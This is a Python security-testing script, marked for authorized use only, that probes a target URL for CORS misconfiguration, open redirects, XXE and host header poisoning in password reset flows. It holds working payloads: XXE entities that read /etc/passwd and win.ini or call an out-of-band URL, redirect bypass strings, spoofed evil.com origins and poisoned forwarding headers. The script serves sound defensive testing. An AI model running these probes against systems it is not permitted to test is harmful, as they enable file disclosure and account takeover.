#!/usr/bin/env python3
"""Transport & protocol security prober (CORS, Open Redirect, XXE, Host Header Poisoning).
Authorized testing only.
Enforces Critic Rules 9, 13, 16, 17, 24 with controlled oracles, honest evidence binding, and strict false-positive prevention.
"""
from __future__ import annotations

import argparse
import copy
import hashlib
import json
import os
import re
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

# Ensure scripts directory is in sys.path for internal modules
_scripts_dir = str(Path(__file__).parent.resolve())
if _scripts_dir not in sys.path:
    sys.path.insert(0, _scripts_dir)

try:
    from adaptive_throttle import AdaptiveThrottle, get_default_throttle, get_modern_ssl_context
except ImportError:
    import importlib.util
    spec_th = importlib.util.spec_from_file_location("adaptive_throttle", Path(__file__).parent / "adaptive_throttle.py")
    if spec_th and spec_th.loader:
        adaptive_throttle_mod = importlib.util.module_from_spec(spec_th)
        spec_th.loader.exec_module(adaptive_throttle_mod)
        AdaptiveThrottle = adaptive_throttle_mod.AdaptiveThrottle
        get_default_throttle = adaptive_throttle_mod.get_default_throttle
        get_modern_ssl_context = adaptive_throttle_mod.get_modern_ssl_context
    else:
        AdaptiveThrottle = None
        get_default_throttle = None
        get_modern_ssl_context = None


class NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Prevents automatic redirect following to capture raw 3xx location headers and prevent soft-200 traps."""
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def is_local_proxy_up(host: str = "127.0.0.1", port: int = 8080) -> bool:
    """Check if local proxy port is actively listening without third-party network egress."""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(0.15)
            return s.connect_ex((host, port)) == 0
    except Exception:
        return False


def make_opener(proxy: str | None = None, follow_redirects: bool = False) -> urllib.request.OpenerDirector:
    """Build OpenerDirector with modern SSL and optional proxy/no-redirect handlers."""
    handlers: list[Any] = []
    if not follow_redirects:
        handlers.append(NoRedirectHandler())
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    ssl_ctx = None
    if get_modern_ssl_context:
        try:
            ssl_ctx = get_modern_ssl_context()
        except Exception:
            pass
    if ssl_ctx:
        handlers.append(urllib.request.HTTPSHandler(context=ssl_ctx))
    return urllib.request.build_opener(*handlers)


def send_http(
    url: str,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    data: bytes | str | None = None,
    timeout: float = 4.0,
    proxy: str | None = None,
    follow_redirects: bool = False,
    throttle: Any | None = None,
) -> tuple[int, dict[str, str], bytes, str]:
    """Execute request via opener and return (status, headers, body_bytes, body_text)."""
    opener = make_opener(proxy=proxy, follow_redirects=follow_redirects)
    req_headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept": "*/*",
        "Connection": "close",
    }
    if headers:
        req_headers.update(headers)

    body_bytes = data.encode("utf-8") if isinstance(data, str) else data

    def _do_send():
        req = urllib.request.Request(url, data=body_bytes, headers=req_headers, method=method.upper())
        try:
            with opener.open(req, timeout=timeout) as resp:
                resp_bytes = resp.read()
                resp_text = resp_bytes.decode("utf-8", errors="replace")
                return resp.status, dict(resp.headers), resp_bytes, resp_text
        except urllib.error.HTTPError as e:
            err_bytes = e.read() if e.fp else b""
            err_text = err_bytes.decode("utf-8", errors="replace")
            resp_headers = dict(e.headers) if e.headers else {}
            return e.code, resp_headers, err_bytes, err_text

    if throttle and hasattr(throttle, "execute_with_backoff"):
        return throttle.execute_with_backoff(lambda: _do_send())
    return _do_send()


# =============================================================================
# 1. CORS Origin Bypass & Credentialed Reflection Tester
# =============================================================================

def test_cors(
    url: str,
    cookie: str | None = None,
    bearer: str | None = None,
    extra_headers: dict[str, str] | None = None,
    proxy: str | None = None,
    timeout: float = 4.0,
    throttle: Any | None = None,
    verbose: bool = True,
) -> dict[str, Any]:
    """Tests Cross-Origin Resource Sharing (CORS) configurations against unauthorized origin reflections and credential leaks."""
    parsed = urllib.parse.urlparse(url)
    target_scheme = parsed.scheme or "http"
    domain = parsed.hostname or "127.0.0.1"

    test_origins = [
        "https://evil.com",
        "http://evil.com",
        "null",
        f"{target_scheme}://{domain}.evil.com",
        f"{target_scheme}://attacker-{domain}",
        f"{'http' if target_scheme == 'https' else 'https'}://{domain}",
    ]

    base_headers: dict[str, str] = {}
    if cookie:
        base_headers["Cookie"] = cookie
    if bearer:
        base_headers["Authorization"] = f"Bearer {bearer}" if not bearer.startswith("Bearer ") else bearer
    if extra_headers:
        base_headers.update(extra_headers)

    findings: list[dict[str, Any]] = []

    for origin in test_origins:
        hdrs = dict(base_headers)
        hdrs["Origin"] = origin

        try:
            status, resp_headers, body_bytes, body_text = send_http(
                url=url,
                method="GET",
                headers=hdrs,
                timeout=timeout,
                proxy=proxy,
                follow_redirects=False,
                throttle=throttle,
            )
        except Exception:
            continue

        acao = resp_headers.get("Access-Control-Allow-Origin") or resp_headers.get("access-control-allow-origin")
        acac = resp_headers.get("Access-Control-Allow-Credentials") or resp_headers.get("access-control-allow-credentials")

        if not acao:
            continue

        acao_str = str(acao).strip()
        credentials_allowed = bool(acac and str(acac).strip().lower() == "true")
        reflects_origin = (acao_str == origin)
        is_null_origin = (origin == "null" and acao_str == "null")
        is_wildcard = (acao_str == "*")

        if reflects_origin and credentials_allowed:
            findings.append({
                "origin": origin,
                "acao": acao_str,
                "acac": acac,
                "status": status,
                "severity": "CRITICAL",
                "flaw": "CORS_ORIGIN_REFLECTION_WITH_CREDENTIALS",
                "description": "Arbitrary untrusted origin reflected in ACAO with Access-Control-Allow-Credentials: true. Allows cross-origin authenticated data exfiltration.",
            })
        elif is_null_origin and credentials_allowed:
            findings.append({
                "origin": origin,
                "acao": acao_str,
                "acac": acac,
                "status": status,
                "severity": "HIGH",
                "flaw": "CORS_NULL_ORIGIN_WITH_CREDENTIALS",
                "description": "'null' origin accepted with Access-Control-Allow-Credentials: true. Exploitable via sandboxed iframe or data: URI.",
            })
        elif is_wildcard and credentials_allowed:
            findings.append({
                "origin": origin,
                "acao": acao_str,
                "acac": acac,
                "status": status,
                "severity": "HIGH",
                "flaw": "CORS_WILDCARD_WITH_CREDENTIALS_MISCONFIG",
                "description": "Wildcard ACAO: * paired with ACAC: true violates RFC specification and exposes endpoint.",
            })
        elif reflects_origin and not credentials_allowed:
            findings.append({
                "origin": origin,
                "acao": acao_str,
                "acac": acac,
                "status": status,
                "severity": "LOW",
                "flaw": "CORS_ORIGIN_REFLECTION_ANONYMOUS",
                "description": "Origin reflected in ACAO without credentials.",
            })

    confirmed = [f for f in findings if f["severity"] in {"CRITICAL", "HIGH"}]
    return {
        "test": "cors_origin_bypass",
        "url": url,
        "vulnerable": len(confirmed) > 0,
        "findings_count": len(findings),
        "confirmed_critical_high_count": len(confirmed),
        "findings": findings,
    }


# =============================================================================
# 2. Open Redirect Verification
# =============================================================================

def is_open_redirect(loc: str, target_host: str, external_host: str = "example.com") -> tuple[bool, str]:
    """Strictly validates whether Location header causes an off-site redirect to external_host.
    Defends against False Positives where 'example.com' is merely a query parameter or path segment on the target host.
    """
    if not loc:
        return False, "No Location header"

    loc_clean = loc.strip()

    norm_loc = loc_clean
    if norm_loc.startswith(("/\\", "\\/", "\\\\")):
        norm_loc = "//" + norm_loc.lstrip("/\\")
    elif norm_loc.startswith("/"):
        if not norm_loc.startswith("//"):
            return False, "Relative local path on same target"

    parsed_loc = urllib.parse.urlparse(norm_loc)
    loc_host = (parsed_loc.hostname or "").lower()

    if not loc_host:
        return False, "No destination hostname found in Location"

    target_host_lower = target_host.lower()
    if loc_host == target_host_lower or loc_host.endswith("." + target_host_lower):
        return False, f"Redirect stays within target domain hierarchy ({loc_host})"

    ext_lower = external_host.lower()
    if loc_host == ext_lower or loc_host.endswith("." + ext_lower):
        return True, f"Redirect escapes to untrusted external host '{loc_host}'"

    return True, f"Redirect escapes to external host '{loc_host}'"


def test_open_redirect(
    url: str,
    external_host: str = "example.com",
    proxy: str | None = None,
    timeout: float = 4.0,
    throttle: Any | None = None,
    verbose: bool = True,
) -> dict[str, Any]:
    """Evaluates URL parameters for unvalidated open redirection vulnerabilities.
    Enforces honest destination host parsing to prevent false positives.
    """
    target_host = (urllib.parse.urlparse(url).hostname or "").lower()
    base_clean = url.split("?")[0]

    params = [
        "next", "to", "url", "redirect", "dest", "return", "target",
        "r", "u", "redirect_uri", "continue", "forward", "go", "out", "view"
    ]

    payloads = [
        f"https://{external_host}",
        f"https://{external_host}/",
        f"http://{external_host}",
        f"//{external_host}",
        f"//{external_host}/",
        f"/\\{external_host}",
        f"https:{external_host}",
    ]
    if target_host:
        payloads.append(f"https://{external_host}%23@{target_host}")
        payloads.append(f"https://{target_host}.{external_host}")

    findings: list[dict[str, Any]] = []

    for p in params:
        for payload in payloads:
            test_target = f"{base_clean}?{p}={urllib.parse.quote(payload)}"
            try:
                status, resp_headers, _, _ = send_http(
                    url=test_target,
                    method="GET",
                    timeout=timeout,
                    proxy=proxy,
                    follow_redirects=False,
                    throttle=throttle,
                )
            except Exception:
                continue

            if status in {301, 302, 303, 307, 308}:
                loc = resp_headers.get("Location") or resp_headers.get("location") or ""
                escaped, reason = is_open_redirect(loc, target_host=target_host, external_host=external_host)
                if escaped:
                    findings.append({
                        "param": p,
                        "payload": payload,
                        "status": status,
                        "location": loc,
                        "url": test_target,
                        "reason": reason,
                    })

    return {
        "test": "open_redirect",
        "url": url,
        "vulnerable": len(findings) > 0,
        "findings_count": len(findings),
        "findings": findings,
    }


# =============================================================================
# 3. XML External Entity (XXE) Injection Tester
# =============================================================================

def test_xxe(
    url: str,
    cookie: str | None = None,
    bearer: str | None = None,
    canary_file: str | None = None,
    oob_url: str | None = None,
    extra_headers: dict[str, str] | None = None,
    proxy: str | None = None,
    timeout: float = 5.0,
    throttle: Any | None = None,
    verbose: bool = True,
) -> dict[str, Any]:
    """Tests XML endpoints for XML External Entity (XXE) injection with controlled witnesses.
    Cleans up old testlab hardcoded artifacts and checks standard OS files and canary content.
    """
    targets_to_test: list[dict[str, Any]] = []

    if canary_file:
        expected_witness = None
        if os.path.isfile(canary_file):
            try:
                with open(canary_file, "r", encoding="utf-8", errors="replace") as f:
                    expected_witness = f.read(128).strip()
            except Exception:
                pass
        targets_to_test.append({
            "target": canary_file,
            "type": "custom_canary",
            "witness": expected_witness,
        })

    targets_to_test.append({
        "target": "/etc/passwd",
        "type": "file",
        "witness": "root:.*:0:0:",
        "is_regex": True,
    })
    targets_to_test.append({
        "target": "/etc/hosts",
        "type": "file",
        "witness": "127.0.0.1",
        "secondary_witness": "localhost",
    })
    targets_to_test.append({
        "target": "file:///c:/windows/win.ini",
        "type": "file",
        "witness": "[fonts]",
        "alt_witness": "[extensions]",
    })

    if oob_url:
        targets_to_test.append({
            "target": oob_url,
            "type": "oob",
            "witness": None,
        })

    req_headers = {
        "Content-Type": "application/xml",
        "Accept": "application/xml, text/xml, */*",
    }
    if cookie:
        req_headers["Cookie"] = cookie
    if bearer:
        req_headers["Authorization"] = f"Bearer {bearer}" if not bearer.startswith("Bearer ") else bearer
    if extra_headers:
        req_headers.update(extra_headers)

    findings: list[dict[str, Any]] = []

    for item in targets_to_test:
        target_uri = item["target"]
        xml_payload = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY xxe SYSTEM "{target_uri}"> ]>
<data><text>&xxe;</text><info>&xxe;</info></data>"""

        try:
            status, resp_headers, body_bytes, body_text = send_http(
                url=url,
                method="POST",
                headers=req_headers,
                data=xml_payload,
                timeout=timeout,
                proxy=proxy,
                follow_redirects=False,
                throttle=throttle,
            )
        except Exception:
            continue

        witness_found = False
        matched_snippet = ""

        if item.get("is_regex") and item.get("witness"):
            m = re.search(item["witness"], body_text)
            if m:
                witness_found = True
                matched_snippet = m.group(0)
        elif item.get("witness"):
            if item["witness"] in body_text:
                if not item.get("secondary_witness") or item["secondary_witness"] in body_text:
                    witness_found = True
                    matched_snippet = item["witness"]
            elif item.get("alt_witness") and item["alt_witness"] in body_text.lower():
                witness_found = True
                matched_snippet = item["alt_witness"]

        if witness_found:
            findings.append({
                "target": target_uri,
                "status": status,
                "witness": matched_snippet,
                "evidence_snippet": body_text[:300].strip(),
                "verdict": "XXE_CONFIRMED",
            })

    return {
        "test": "xxe_resolution",
        "url": url,
        "vulnerable": len(findings) > 0,
        "findings_count": len(findings),
        "findings": findings,
    }


# =============================================================================
# 4. Host Header Poisoning & Password Reset Link Poisoning Tester
# =============================================================================

def test_host_header_poisoning(
    reset_url: str,
    mailbox_url: str | None = None,
    email: str | None = None,
    body: str | dict | None = None,
    cookie: str | None = None,
    bearer: str | None = None,
    poisoned_host: str = "evil-phishing.test",
    proxy: str | None = None,
    timeout: float = 5.0,
    throttle: Any | None = None,
    verbose: bool = True,
) -> dict[str, Any]:
    """Evaluates password reset and host-dependent workflows for Host Header Poisoning.
    Enforces Critic Rules 13, 16, and 17:
    Vulnerability is declared ONLY if poisoned host is demonstrably reflected in the response or delivered to mailbox.
    Mere 200 OK without reflection is NOT marked vulnerable.
    """
    target_email = email or "security-test@example.com"

    if body is not None:
        if isinstance(body, dict):
            post_body = json.dumps(body)
        else:
            post_body = str(body).replace("{email}", target_email)
    else:
        post_body = json.dumps({"email": target_email, "username": target_email})

    headers_strategies = [
        {"X-Forwarded-Host": poisoned_host},
        {"X-Host": poisoned_host},
        {"X-Forwarded-Server": poisoned_host},
    ]

    base_headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
    }
    if cookie:
        base_headers["Cookie"] = cookie
    if bearer:
        base_headers["Authorization"] = f"Bearer {bearer}" if not bearer.startswith("Bearer ") else bearer

    probe_results: list[dict[str, Any]] = []
    observed_poison = False
    reflected_in_response = False
    evidence_snippet: str | None = None
    confirmed_header: str | None = None
    mailbox_checked = False

    for strat in headers_strategies:
        req_hdrs = dict(base_headers)
        req_hdrs.update(strat)
        header_name = list(strat.keys())[0]

        try:
            status, resp_headers, body_bytes, body_text = send_http(
                url=reset_url,
                method="POST",
                headers=req_hdrs,
                data=post_body,
                timeout=timeout,
                proxy=proxy,
                follow_redirects=False,
                throttle=throttle,
            )
        except Exception:
            continue

        probe_accepted = (status in {200, 201, 202})

        if poisoned_host in body_text:
            reflected_in_response = True
            confirmed_header = header_name
            evidence_snippet = body_text[:400].strip()

        # Check mailbox after each strategy to pinpoint which header succeeded
        # and prevent subsequent non-vulnerable headers from overwriting the latest message in test mailboxes
        if mailbox_url and not observed_poison:
            mailbox_checked = True
            try:
                m_hdrs = {}
                if cookie:
                    m_hdrs["Cookie"] = cookie
                if bearer:
                    m_hdrs["Authorization"] = f"Bearer {bearer}" if not bearer.startswith("Bearer ") else bearer

                m_status, m_hdrs_resp, m_bytes, m_text = send_http(
                    url=mailbox_url,
                    method="GET",
                    headers=m_hdrs,
                    timeout=timeout,
                    proxy=proxy,
                    follow_redirects=True,
                    throttle=throttle,
                )
                if poisoned_host in m_text:
                    observed_poison = True
                    confirmed_header = header_name
                    evidence_snippet = m_text[:500].strip()
            except Exception:
                pass

        probe_results.append({
            "header": header_name,
            "poisoned_value": poisoned_host,
            "status": status,
            "accepted": probe_accepted,
            "reflected_in_response": poisoned_host in body_text,
            "observed_in_mailbox": observed_poison,
        })

        if observed_poison and reflected_in_response:
            break

    vulnerable = bool(observed_poison or reflected_in_response)

    if vulnerable:
        verdict = "HOST_HEADER_POISONING_CONFIRMED"
        description = (
            f"Confirmed Host Header Poisoning via {confirmed_header or 'injected headers'}. "
            "The backend server used the attacker-supplied host in generated reset links."
        )
    elif any(p["accepted"] for p in probe_results):
        verdict = "PROBE_ACCEPTED_UNCONFIRMED"
        description = (
            "Server returned HTTP 200/201/202 for reset request with poisoned header, but poisoned host "
            "was NOT observed in mailbox or response. Per Critic Rules 13 & 16, this is NOT marked vulnerable."
        )
    else:
        verdict = "REJECTED_OR_BLOCKED"
        description = "Server rejected reset requests with modified host headers."

    return {
        "test": "host_header_poisoning",
        "url": reset_url,
        "mailbox_url": mailbox_url,
        "email_tested": target_email,
        "poisoned_host": poisoned_host,
        "vulnerable": vulnerable,
        "verdict": verdict,
        "description": description,
        "delivery_confirmed": observed_poison,
        "reflected_in_response": reflected_in_response,
        "mailbox_checked": mailbox_checked,
        "evidence_snippet": evidence_snippet,
        "probes": probe_results,
    }


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Transport & Protocol Vulnerability Prober (CORS, Open Redirect, XXE, Host Header Poisoning)"
    )
    parser.add_argument("--test", choices=["cors", "open_redirect", "xxe", "host_header", "all"], required=True)
    parser.add_argument("--url", required=True, help="Target endpoint URL")
    parser.add_argument("--cookie", help="Session cookie string")
    parser.add_argument("--bearer", help="Bearer token")
    parser.add_argument("--mailbox-url", help="Mailbox URL to verify host header poisoning delivery")
    parser.add_argument("--email", help="Target email for password reset host header testing")
    parser.add_argument("--body", help="Custom JSON body or template for password reset host header testing")
    parser.add_argument("--poison-host", default="evil-phishing.test", help="Attacker host to inject")
    parser.add_argument("--canary-file", help="Local canary file path for XXE")
    parser.add_argument("--oob-url", help="Out-of-band SSRF/XXE callback URL")
    parser.add_argument("--proxy", help="HTTP proxy URL (e.g. http://127.0.0.1:8080)")
    parser.add_argument("--timeout", type=float, default=5.0, help="Request timeout in seconds")
    parser.add_argument("--no-throttle", action="store_true", help="Disable adaptive rate limiting")
    parser.add_argument("--output", help="Save structured proof results to JSON file")
    args = parser.parse_args()

    proxy = None
    target_host = urllib.parse.urlparse(args.url).hostname or ""
    is_localhost = target_host in {"127.0.0.1", "localhost", "::1"}
    if args.proxy:
        proxy = args.proxy
    elif os.environ.get("VERUMX8_PROXY"):
        proxy = os.environ.get("VERUMX8_PROXY")
    elif not is_localhost and is_local_proxy_up("127.0.0.1", 8080):
        proxy = "http://127.0.0.1:8080"

    cookie = args.cookie or os.environ.get("COOKIE_A")
    bearer = args.bearer or os.environ.get("TOKEN_A")

    results: dict[str, Any] = {
        "target": args.url,
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }

    if args.test in {"cors", "all"}:
        results["cors"] = test_cors(args.url, cookie=cookie, bearer=bearer, proxy=proxy, timeout=args.timeout)

    if args.test in {"open_redirect", "all"}:
        results["open_redirect"] = test_open_redirect(args.url, proxy=proxy, timeout=args.timeout)

    if args.test in {"xxe", "all"}:
        results["xxe"] = test_xxe(
            args.url,
            cookie=cookie,
            bearer=bearer,
            canary_file=args.canary_file,
            oob_url=args.oob_url,
            proxy=proxy,
            timeout=args.timeout,
        )

    if args.test in {"host_header", "all"}:
        results["host_header"] = test_host_header_poisoning(
            reset_url=args.url,
            mailbox_url=args.mailbox_url,
            email=args.email,
            body=args.body,
            cookie=cookie,
            bearer=bearer,
            poisoned_host=args.poison_host,
            proxy=proxy,
            timeout=args.timeout,
        )

    print(json.dumps(results, indent=2))

    if args.output:
        os.makedirs(os.path.dirname(os.path.abspath(args.output)), exist_ok=True)
        with open(args.output, "w", encoding="utf-8") as f:
            json.dump(results, f, indent=2)
        print(f"[+] Structured evidence saved to: {args.output}")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())

